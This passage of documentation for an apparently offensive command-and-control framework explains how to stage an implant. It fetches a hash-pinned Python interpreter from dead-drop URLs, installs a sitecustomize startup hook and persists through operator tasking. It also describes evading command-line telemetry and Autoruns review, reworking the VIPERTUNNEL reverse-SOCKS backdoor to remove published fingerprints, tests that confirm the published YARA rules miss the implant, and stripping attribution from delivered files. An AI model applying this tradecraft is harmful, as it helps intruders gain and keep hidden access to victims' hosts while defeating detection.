The ordinary artifact is `printf %s "…" | python3 -`, and a one-liner
cannot install Python. The second artifact shape from the same generator
is a **stager** — a POSIX shell script and a PowerShell script — which:

1. **probes** for a usable interpreter and, finding one, runs the
   ordinary one-liner and stops there;
2. otherwise walks an ordered **dead-drop list** until one answers with
   the bytes its pinned hash names;
3. lays out `<base>/` with the interpreter, `Lib/sitecustomize.py` and
   the payload under the build's generated names;
4. starts the brought interpreter bare.

Then, as an operator step rather than something the stager does:

5. **task `persist` to the agent as soon as it checks in.** The stager
   installs no persistence — see *Two things the build decided* below for
   why that is deliberate — and on a staged host there is nothing else to
   fall back on: the only Python there is the one the stager brought,
   under a `base_dir` this build generated, so "staged, not persisted,
   then rebooted" leaves nothing running and nothing an operator can
   find again. The layout is at least recoverable, because the
   generator's response reports `base_dir`, `payload_name` and `gate`,
   but recovering it by hand is not the plan. `persist` installs the
   autorun entry under the build's own generated name and
   `unpersist` removes exactly that.

"Optional" is a runtime property, not a build flag: it brings something
only when it finds nothing.

**On Windows the stager is the route, and the inline one-liner is not.**
The generated `python -c "…"` is **over 300 KB** — measured 301.8 KB
with one layer, 308.1 KB at the default of three and 317.7 KB at six —
so it exceeds both the 8191 character `cmd.exe` command line and the
32767 character `CreateProcess` limit by more than an order of
magnitude, and cannot be delivered on that platform at any quoting.
(Those figures are a measurement of today's `beacon.py` and grow with
it; what the test pins is the **bound**, that every artefact stays over
131072 characters, which is what makes the conclusion hold whatever the
file's size does next. This paragraph quoted 135 KB for long enough to
be wrong by 2.3× — it was already stale before the way out doubled the
file.)

It is still emitted, because it is the text the
Windows stager runs through `Invoke-Expression` when its probe finds a
Python — where there is no length limit — and because an operator may
paste it into something that does not go through `cmd.exe`. Both
one-liners are therefore double-quoted with single quotes inside, and the
stage carries no `$`, backtick, backslash or `"`, so the same stage
survives `sh`, `cmd.exe` and `Invoke-Expression` alike.

**On Linux the payload cannot be an argument at all.** The kernel refuses
any single `argv` entry over 131072 bytes (`MAX_ARG_STRLEN`), and the
generated stage is larger, so `python3 -c "…"` fails to exec with
`Argument list too long` however it is quoted. macOS has no such limit,
which is why this went unnoticed. The Unix one-liner is therefore
`printf %s "…" | python3 -`: the payload travels on python's stdin, and
`printf` is a builtin of dash, bash and busybox ash, so nothing execs it
and the artifact is still one line. `%s` keeps the stage out of the format
string, so a `%` inside it is data. The POSIX stager carries the same
text through `eval '…'`, which is why it needed no change.

### The dead-drop list, and the hash that has no override

The list is `[{url, sha256}]`, **ordered**, and the team server is
optional and last — or absent, which is the point of it. With an external
drop the target speaks only to GitHub, S3 or a CDN until the first beacon
check-in, so staging does not burn the C2 address. An empty list is
supported: the script probes, and refuses.

**Hash verification is mandatory and has no override.** There is no
argument, no environment variable in the emitted text and no branch in
either template that unpacks or starts anything before a `sha256` has
matched its pin. A host with no digest tool refuses rather than proceeds.

The reason is blunt: **an unverified drop is remote code execution in our
own implant**, and whoever could write to that location would own every
host staged from it. Revocation is deleting the drop; the liveness check
beside `beacon-gist` is reused only to ask "is this drop still
answering", never as an upload path.

Build the bundle locally and upload it by hand. The three per-build
values on that command line come back in the generator's response —
`base_dir`, `payload_name` and `gate`, beside `tunnel_identity` — so
they are read off the build that produced the payload rather than
guessed:

```sh
python3 tools/build_interpreter_bundle.py \
    --distribution python-3.11.9-embed-amd64.zip \
    --expect-sha256 <the hash published for that file> \
    --payload <the build's generated artifact> \
    --payload-name <the response's payload_name> \
    --base-dir <the response's base_dir> \
    --gate <the response's gate> \
    --out bundle.zip
```

**A mismatch here is silent, which is why the values come from the
response.** The startup hook runs whatever payload name the bundle was
built with, so the payload still starts; it is the `argc` gate that then
looks for a payload which is not there and falls back to the `path`
gate — reversing the telemetry choice the `gate` flag was set to make.
None of the three is a secret: all three are already inside the artifact
and inside the rendered stager. The PSK is the value that never comes
back out of the team server, and it is not in the response.

It renders the startup hook itself, verifies the distribution **before**
it opens it, writes one zip, and prints the `{url, sha256}` entry to
paste into the build's drop list once the file is uploaded. No server
route builds or publishes anything.

### Two things the build decided that are easy to assume otherwise

**No tool assembles a POSIX bundle.** `tools/build_interpreter_bundle.py`
takes the **Windows embeddable distribution** and nothing else, so the
POSIX stager has a verified fetch mechanism and no supported bundle
source. Point it at a drop and it will fetch, verify and unpack whatever
is there; nothing in this repository produces that file for a POSIX host.
Its value today is its **probe-and-delegate** path: on a host that has a
Python it runs the ordinary one-liner, which is the common case on Linux
and macOS. That one-liner is the `printf … | python3 -` form because a
single `argv` entry over 131072 bytes cannot be exec'd on Linux (see
above); a `python3 -c "…"` form would make this path fail there.

**The stager installs no persistence**, although an earlier design step
said it would. The per-build autorun name, the gate and the payload name
live in the build's `persistence` block and are acted on by the beacon's
own persist task, which already removes exactly what it installed; a
second copy of that logic in two shell languages would drift. So
persistence is an **explicit operator action** — step 5 of the sequence
above, task `persist` to the agent, immediately after a staged host
checks in — rather than an automatic consequence of staging. The
stager's last act is to start the brought interpreter bare, which is
what runs the startup hook under either gate; nothing has yet made that
survive a reboot.

### The gate, since two things above refer to it

A brought-interpreter build carries a `sitecustomize.py` inside the
interpreter's own `Lib/`, which `site` imports at startup. What it does
then depends on a per-build switch, `gate: "path" | "argc"`:

| Gate | The autorun entry | The trade |
|---|---|---|
| `path` (**default**) | names a plausible script path beside the interpreter | unremarkable in Autoruns; the payload path is on the command line |
| `argc` | names the interpreter and nothing else; the hook checks its own `argc` through `ctypes.pythonapi.Py_GetArgcArgv` and runs the payload only when launched bare | nothing in command-line telemetry, at the cost of a `pythonw.exe` with no arguments — which barely occurs legitimately, and was the lead that unravelled the original |

`path` is the default because that trade is the right way round for most
engagements, and flipping it is one build flag. It is also the safer
default against the `._pth` trap in *Known limits* below: if the hook
never runs at all, the `path` gate still works — the command line names
the payload and the interpreter runs it — whereas `argc` leaves an
autorun entry that starts an interpreter and nothing else.

**`sitecustomize.py` requires an interpreter we brought:** dropped into a
host's system Python it would arm on every Python invocation by every
user. So the two features are coupled — no brought interpreter, no hook,
and the gate switch has no effect.

---

## Configuring it

Two blocks in `configs/raccoon.yaml`, and the key names do not say which
is which, so each says so in the file.

| Block | What it is | A drop-box runs |
|---|---|---|
| `c2.tunnel` | **this host as the near end** — the endpoint, which dials out | yes, on the Pi, with no beacon above it |
| `c2.tunnel_server` | **this host as the far end** — opens the socket endpoints dial in to | never |

### Two sources for the server, and which one wins

The far end has a second source since 2026-12-02: **the console**. Press
*New tunnel server*, give it a port, and the block is kept in
`data_dir/tunnel-server.json`, owner-readable only. `configs/raccoon.yaml`
is never written to — it is half documentation, and a machine rewrite
would return it without a single comment.

**One tunnel server per deployment**, so unlike the listeners these two
halves cannot both be live, and the precedence is stated rather than
discovered:

| In the file | In the store | What runs | `origin` says |
|---|---|---|---|
| a block with `enabled: true` | anything | the file's | `yaml` |
| nothing, or `enabled: false` | a block | the store's | `console` |
| nothing | nothing | no tunnel server | — |

A shipped `c2.tunnel_server` block is `enabled: false`, so the commonest
deployment *mentions* a tunnel server and has none — and the store is
free to supply one there. "Configures" means the validator answered a
block, not that the file names the key.

Both halves go through the **same validator** the next start runs, so
what the console accepts the next start accepts, and a refusal is that
validator's own sentence with the field named. The two are forgiven
differently on failure, and that asymmetry is deliberate: a broken block
in the file is fatal, because a tunnel server that was silently not
configured shows up as an endpoint that never appears; a broken block in
the store is a logged warning and a drop, because nobody should be locked
out of their own team server by a convenience file.

A tunnel server created in the console **comes back serving** after a
restart if it was serving when the server stopped — the same promise a
console-created listener makes, for the same reason. One created and not
started comes back stopped, and is still there. *Start* and *Stop* in the
console each write that answer back, so a port you closed on purpose
stays closed and one you opened comes back open.

A block in the file **wins outright**, not just for what runs: a store
left over from before that block was written is ignored by the boot pass
and cannot be removed from the console, because removing it would appear
to take away the file's server and would last until the next start.

A stored block the validator refuses leaves the deployment with **no**
tunnel server — correctly — and the console says which field it refused
and offers *Remove*. Nothing about that state requires a shell.

**The console will not write the shell port range.** A shell port is a
root shell on the implant host, the absence of the range is the whole
switch, and a store that carried one would open that port because a file
in the data directory said so — so it is refused **by field name**, in
the store and in the create request both. The strip says the range is
missing and names the two settings and this file; the create form says it
before you press anything. Which is why the only `origin` a shell range
can have is `yaml`.

*Remove* in the console acts on the store alone. A `c2.tunnel_server`
block would come straight back on the next start, so removing it there is
refused with a sentence naming the file rather than appearing to work.

A server started with `--no-manage-listeners` manages no child processes,
and that includes one created here: *Create* writes the block and reports
the object as `unmanaged` rather than spawning something the launch flag
says this server will not stop.

A build generated by the team server carries the same eight `c2.tunnel`
fields baked in and **reads none of this file**. So every one of those
eight is a **generation-time** choice for a generated build and a
**file** choice only for a standalone endpoint — which is why the crypto
section above has a table instead of a YAML snippet, and why "edit the
YAML and restart" is the wrong instruction for the common artifact.
Changing any of the eight on a generated build means generating a new
build.

**The PSK is deliberately not in the file.** Under `Noise_NKpsk0` the
endpoint presents no static key, so the PSK plus the server's public key
is the entire credential, and a shared secret does not belong in
something that is in git and will be pasted into a ticket — the same rule
that keeps `RACCOON_LISTENER_TOKEN` out of it. It comes from
`RACCOON_TUNNEL_PSK`, which `services/raccoon-tunnel.service` supplies
through an `EnvironmentFile`, and a `psk` key found in the YAML is
refused **by name** rather than ignored.

One port on the server side serves the command channel and every relay,
so a single `CONNECT` rule is enough to cross a corporate proxy. That is
also why the endpoint can get out at all: it reuses the beacon's own
proxy discovery and its NTLM `CONNECT` relay.

**Every relay goes to the port the build was configured with**, never to
the port the tunnel server bound locally. The two differ whenever
anything translates ports in between — a redirector, a NAT — and the
configured one is the only one the target can reach, which the command
channel has just demonstrated. So `tunnel.server`/`tunnel.port` in the
generation request is the address as the target's network sees it, and
`bind_port` in `c2.tunnel_server` is this host's own; they are allowed to
disagree and nothing on the endpoint reads the server's number.

---

## Running it

From the console: the plug icon in the header, then *New tunnel server*
if this deployment has none, and *Start*. *Stop* asks first and says how
many endpoints it is about to drop. By hand, the server side:

```sh
python3 -m software.c2.tunnel --bind-host 0.0.0.0 --bind-port 8446 \
    --socks-port-first 19050 --socks-port-last 19099 \
    --key-store ~/.raccoon-c2/tunnel/keys.json \
    --state-path ~/.raccoon-c2/tunnel/ports.json
```

No secret is ever an argument: the control token comes from the
environment, and `--key-store` is a *path*, not key material. The process
prints one line to stdout (`control-port <n>`) and sends everything else
to stderr.

The endpoint side on a drop-box is
`python -m software.c2.tunnel_standalone` under
`services/raccoon-tunnel.service` — unprivileged, opening no socket. The
unit file's own comments say why the server side must never run there.

---

## Not matching the rules the protocol came from

This protocol is derived from **VIPERTUNNEL**, the Python reverse-SOCKS
backdoor InfoGuard Labs documented in *Slithering Through the Noise*
(2026-04-09). It keeps that family's **shape** — one command channel, a
SOCKS5-shaped exchange per relay in which the implant is the server — and
replaces its **bytes**. The first four rows below will read as *bugs* to
anybody who knows the original, and are not: they are RFC 1928 as
written, which the original was not.

| Field | The original | Here |
|---|---|---|
| SOCKS version byte | stripped from greeting, request and reply | restored, `0x05`, and checked on decode |
| `RSV` | absent | present, `0x00`, and checked on decode |
| Ports | **little-endian** | **big-endian**, per RFC 1928 §4 |
| Success status | `1`, with `0` for failure | **`0`**, per RFC 1928 §6 |
| `ATYP=4` (IPv6) | refused | supported |
| Keep-alive | a zero `uint16` | `MSG_PING` / `MSG_PONG` |
| Getting out | a bare `socket.connect((ip, 443))` | a configured proxy, then discovery, then direct — with its own `CONNECT` and NTLM relay |
| Session dial-back | a fresh high port per pending session | one port, with a 32-byte token in the first authenticated payload |
| The second process | the payload on the command line, where `ps` and `/proc/<pid>/cmdline` published it to every local user — and is how the family's hosts were enumerated | `python -` with the source on stdin: an unremarkable command line and nothing on disk |

The frame length prefix is big-endian for the same reason the ports are,
and not because the framing needs it either way: the original's
little-endian numbers are a published, scannable trait, and a fingerprint
we do not need is one we do not keep. Its keep-alive was a zero `uint16`
— the bytes `00 00`, answered to every connection on its port, which is
how its infrastructure was mapped across hosting providers with one scan.
So an empty frame, which is those two bytes exactly, is refused by both
`write_frame` and `read_frame` here rather than merely left unused, and an
unauthenticated peer gets no bytes at all.

The write-up that documented that family published YARA rules, two of
which bear on this work, and `software/tests/test_tunnel_yara.py` is what
measures the result. **It is two tiers, and they prove different things** —
worth knowing before quoting either.

| Tier | What runs | What it proves |
|---|---|---|
| 1 | the two published rules, compiled by real **YARA** against the generated artifact | the real claim: the rules as published do not match. **Skipped when the `yara` binary is not on `PATH`** |
| 2 | a substring assertion over the rules' distinctive strings, always | that **no listed marker survives generation** — **not that no rule matches** |

Tier 2 is weaker in two specific ways. A rule can match on a string
nobody listed, and a string can survive in a form a substring search does
not see. It is a regression guard, not a proof.

**And tier 1 has a caveat that has to be stated wherever it is quoted:
both published rules are bounded by `filesize < 60KB`, and the generated
artifact is roughly five times that.** Neither rule can fire on it
whatever it contains, so a bare "no match" would have two independent
causes and only one of them is about our bytes. Two tests beside it
remove that ambiguity rather than leaving it in a footnote:

- `test_the_checked_in_rules_still_match_what_they_were_written_for`
  synthesises a small file out of the marker list and requires both rules
  to fire on it, so a zero-match on the artifact is at least a statement
  about a working rule file and a working engine rather than about a rule
  that compiled to nothing.
- `test_the_rules_do_not_match_even_without_their_filesize_bound` strips
  the `filesize` clause at run time, into a temporary directory, and
  scans the artifact again. **It passes: neither rule matches the
  artifact even unbounded.** So the artifact escapes the published rules
  on their strings and not merely on its size — which is the claim worth
  making, and the one the size bound would otherwise have hidden.

The checked-in copies are `software/tests/data/vipertunnel.yar` and
`vipertunnel_typos.yar`. **They are not the rules as published:** the
`vt.metadata.file_type` clause is removed from each condition, because
plain YARA cannot evaluate the `vt` module, and a header comment in each
file records that edit and names its source. Removing a condition only
makes a rule easier to match, so a "no match" from these copies is at
least as strong a claim as one from the originals.

One honest note on the strings. `beacon.py` has a `_bridge` method on its
NTLM proxy relay that predates this work entirely, and one of the rules
looks for `def _bridge(self):`. Both of our methods take arguments, so
the published string does not appear — the name collides and the
signature does not. The test is what settles that, and it is why the
marker list carries the literal rather than the name.

What the delivered artifact also does not carry is **its own
attribution**. Those three names are written at the top of this section
and in `software/c2/tunnel/protocol.py`, and they are deliberately in
neither `beacon.py` nor anything the generator renders onto a host: the
generator reads `beacon.py` and ships its comments verbatim, so a section
comment naming the family or citing the analysis would hand an analyst
both the family and the write-up that burned it. The marker list carries
those three names alongside the rule strings, so a future paste cannot
bring them back. **Name the provenance here; never in a file that is
delivered.**

---

## Known limits of this arrangement

- **No tool assembles a POSIX bundle**, as above. The POSIX stager
  fetches and verifies correctly and has nothing in this repository to
  fetch.
- **The `._pth` and the `argc` gate are pending verification on a real
  Windows host.** The embeddable distribution ships a `python<XY>._pth`
  that does not import `site`, and `site` is what imports
  `sitecustomize`; the bundle builder rewrites it and refuses any shape
  it has not seen, but both halves want checking against the exact pinned
  distribution.
- **The bundle hash is not reproducible across zlib builds.** Member
  names, order, timestamps, modes, contents and the deflate level are
  pinned; the deflate stream belongs to zlib, so a build against
  zlib-ng can differ from byte-identical inputs. The consequence is a
  false alarm between two operators comparing hashes, never a weakening
  of what the stager verifies — that is the hash of the file actually
  uploaded.
- **An endpoint stop is never immediate.** It is a task. If you need the
  tunnel gone now, stop the server and accept that it takes every other
  endpoint with it.
- **A tunnel on the pure-Python cipher is slow, not broken.** The panel
  says so per row because nothing else will.

---

## See also

- [`docs/LISTENERS.md`](LISTENERS.md) — the other arrangement, and the
  one whose central guarantee this inverts.
- [`docs/REDIRECTOR.md`](REDIRECTOR.md) — putting a front host in front
  of the beacon socket.
- [`docs/AGENT.md`](AGENT.md#known-limits) — *Known limits*, held by a
  test that fails if an entry is fixed and left in the list.
